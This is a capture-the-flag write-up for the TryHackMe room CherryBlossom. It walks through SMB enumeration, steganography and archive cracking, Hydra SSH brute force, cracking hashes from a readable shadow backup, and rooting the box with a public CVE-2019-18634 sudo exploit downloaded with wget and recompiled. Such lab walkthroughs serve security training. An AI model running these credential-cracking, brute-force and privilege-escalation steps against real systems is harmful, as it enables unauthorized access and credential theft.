# CherryBlossom — TryHackMe Writeup

## Room Details

| Field | Details |
| :--- | :--- |
| **Room Name** | CherryBlossom |
| **Platform** | TryHackMe |
| **Difficulty** | Hard |
| **Room Link** | [https://tryhackme.com/room/cherryblossom](https://tryhackme.com/room/cherryblossom) |

![](Attachment/banner.png)

---

## 1. Reconnaissance & Enumeration

### Nmap Scan

An initial Nmap scan was performed against the target to identify open TCP ports and running services:

```text
Host is up, received echo-reply ttl 62 (0.057s latency).
Scanned at 2026-12-15 01:04:25 IST for 12s
Not shown: 997 closed tcp ports (reset)
PORT    STATE SERVICE     REASON         VERSION
22/tcp  open  ssh         syn-ack ttl 62 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
139/tcp open  netbios-ssn syn-ack ttl 62 Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn syn-ack ttl 62 Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
Service Info: Host: UBUNTU; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The scan reveals OpenSSH on port `22` and Samba (SMB) on ports `139` and `445`.

### SMB Enumeration

Next, `enum4linux` was executed to enumerate SMB shares, users, and workgroup information:

```bash
enum4linux -a target.thm
```

Connecting to the `Anonymous` SMB share with null authentication revealed a file named `journal.txt`:

```bash
smbclient //target.thm/Anonymous -N
```

```text
  journal.txt                         N  3470998  Mon Feb 10 05:50:53 2020
```

Inspecting the contents of `journal.txt` with CyberChef's **Detect File Type** operation showed that it is a Base64-encoded PNG image:

![](Attachment/journal.png)

---

## 2. Decoding, Steganography & File Analysis

Decoding `journal.txt` from Base64 produced a PNG image (`decode.png`):

```bash
base64 -d journal.txt > decode.png
```

![](Attachment/decode.png)

Using `stegpy` to check `decode.png` for embedded steganographic data extracted an archive named `_journal.zip`:

```bash
stegpy decode.png
```

```text
File `_journal.zip` succesfully extracted from decode.png
```

Running `file` on `_journal.zip` showed that its file signature was disguised as JPEG image data:

```bash
file _journal.zip
```

```text
_journal.zip: JPEG image data
```

Standard ZIP archives start with the magic number `50 4B 03 04`. The header bytes of `_journal.zip` were repaired using `hexedit`:

```bash
hexedit _journal.zip
```

![](Attachment/magic.png)

Once the ZIP header was restored, John the Ripper was used with `rockyou.txt` to crack the password-protected PKZIP archive:

```bash
john --format=PKZIP --wordlist=/usr/share/wordlists/rockyou.txt
```

Extracting `_journal.zip` yielded `Journal.ctz`. Inspecting it with `file` revealed it is actually a 7-Zip archive:

```bash
file Journal.ctz
```

```text
Journal.ctz: 7-zip archive data, version 0.4
```

Extracting the hash with `7z2john` and cracking it with John the Ripper (`rockyou.txt`) recovered the archive password (`********`):

![](Attachment/Screenshot%20From%202026-12-15%2002-19-31.png)

Using `7z` with the cracked password extracted the CherryTree document (`Journal.ctd`):

![](Attachment/Screenshot%20From%202026-12-15%2002-21-27.png)

Opening `Journal.ctd` in CherryTree and navigating to **Work Stuff / Unusual Occurences** revealed the first flag:

![613](Attachment/Screenshot%20From%202026-12-15%2002-23-06.png)

**User Flag (Journal):**

```text
THM{*******b7618f8f6a*******}
```

Reviewing the **Diary / 08/02/20** entry in CherryTree mentioned the author's girlfriend, **Lily**, along with a custom password list (`cherry-blossom.list` under **Work Stuff / Wordlists**):

![](Attachment/Screenshot%20From%202026-12-15%2002-32-58.png)

---

## 3. Initial Access (SSH)

With the discovered username `lily` and the wordlist extracted from the CherryTree journal (`cherry-blossom.list`), `hydra` was used to brute-force SSH credentials:

```text
Username : lily
```

```bash
hydra -l lily -P cherry-blossom.list ssh://target.thm
```

![](Attachment/Screenshot%20From%202026-12-15%2002-40-22%202.png)

Hydra successfully identified valid SSH credentials for `lily`:

```text
[22][ssh] host: target.thm   login: lily   password: Mr.********
```

Logging in over SSH as `lily` provided an initial shell on the target host:

![](Attachment/Screenshot%20From%202026-12-15%2002-47-38.png)

---

## 4. Lateral Movement 
(`lily` -> `johan`)

Enumerating Lily's home directory (`ls -la`) showed no notable files:

> Nothing is in the files.

![](Attachment/Screenshot%20From%202026-12-15%2002-49-31.png)

Inspecting `/etc/passwd` confirmed the local user accounts with login shells, including `johan` and `lily`:

```bash
cat /etc/passwd
```

```text
root:x:0:0:root:/root:/bin/bash
....
johan:x:1001:1001::/home/johan:/bin/bash
lily:x:1002:1002::/home/lily:/bin/bash
```

Checking `/var/backups/` uncovered a readable `shadow.bak` file:

![](Attachment/Screenshot%20From%202026-12-15%2002-54-17.png)

Viewing `shadow.bak` exposed the SHA-512 password hashes for system users, including `johan`:

![](Attachment/Screenshot%20From%202026-12-15%2002-59-45.png)

Johan's hash was saved to `johan.hash` and cracked with John the Ripper:

```bash
john --format=sha512crypt --wordlist=/usr/share/wordlists/rockyou.txt johan.hash
```

![](Attachment/Screenshot%20From%202026-12-15%2003-04-03.png)

This recovered Johan's password:

```text
##******##   (johan)
```

Switching to `johan` allowed reading `user.txt`:

```bash
cat user.txt
```

```text
THM{****d54e24dc84****}
```

---

## 5. Privilege Escalation (`johan` -> `root`)

Running `sudo -l` as `johan` displayed asterisks while typing the password:

![](Attachment/priv.png)

> We are prompted for Johan’s password, which is not unusual. What _is_ unusual is that we’re able to see asterisks as we type.
>
> This means that there’s an activated setting called `pwfeedback` that, with vulnerable versions of sudo, will let us gain root permissions directly (CVE-2019-18634); coincidentally, the same one I demonstrated in my recent [Sudo Buffer Overflow](https://tryhackme.com/room/sudovulnsbof) room on TryHackMe. Unlike in the walkthrough though, this time we’ll be starting from scratch.

### Proof of Concept (POC)

Sending an oversized payload with null bytes into `sudo -S` triggered a segmentation fault, confirming the `sudo` version is vulnerable to **CVE-2019-18634**:

![](Attachment/poc.png)

> Yes! That’s a segmentation fault, meaning that we’re vulnerable to CVE-2019-18634.

### Downloading & Transferring the Exploit

The public CVE-2019-18634 exploit source code was downloaded and transferred to `/tmp` on the target:

```bash
wget https://raw.githubusercontent.com/saleemrashid/sudo-cve-2019-18634/master/exploit.c
```

![](Attachment/exploit.png)

### GCC / GLIBC Compatibility Issue

While executing the CVE-2019-18634 exploit from the `johan` account, the binary failed with the following error:

```text
./exploit
./exploit: /lib/x86_64-linux-gnu/libc.so.6:
version `GLIBC_2.34' not found (required by ./exploit)
```

**Cause:**

The exploit was compiled on Kali Linux 2026.4 using GCC 16.2.0. The resulting binary required `GLIBC_2.34`, whereas the target machine used `GLIBC 2.27`.

Verified the required GLIBC versions:

```bash
strings exploit | grep GLIBC_
```

![](Attachment/problem-1.png)

The output confirmed the incompatible dependency:

```text
GLIBC_2.34
__libc_start_main@GLIBC_2.34
```

### Solution: Compile Using Ubuntu 18.04 Docker

Instead of modifying Kali's system libraries, an Ubuntu 18.04 Docker container was used to build the exploit against its older GLIBC environment:

```bash
sudo docker run --rm -it \
  --platform linux/amd64 \
  -v "$PWD":/work \
  -w /work \
  ubuntu:18.04 \
  bash -c '
    cat > /etc/apt/sources.list <<EOF
deb http://ua.releases.ubuntu.com/ubuntu-archive/ubuntu bionic main universe
deb http://ua.releases.ubuntu.com/ubuntu-archive/ubuntu bionic-updates main universe
deb http://ua.releases.ubuntu.com/ubuntu-archive/ubuntu bionic-security main universe
EOF

    apt-get update &&
    apt-get install -y gcc libc6-dev &&
    gcc exploit.c -o exploit &&
    echo "[+] Compilation completed"
  '
```

Finally, verified the binary's GLIBC requirements:

```bash
strings exploit | grep GLIBC_
```

![](Attachment/verify.png)

**Result:** The exploit was rebuilt against an older GLIBC environment to address the target's GLIBC 2.27 compatibility requirement.

![](Attachment/problem.png)

Executing the recompiled `./exploit` binary on the target spawned a `root` shell (`uid=0(root)`), allowing retrieval of `/root/root.txt`:

![](Attachment/exploit-1.png)

**Root Flag:**

```text
THM{***e228a567288d12e301f2f***}
```

---

Thank you for reading! 
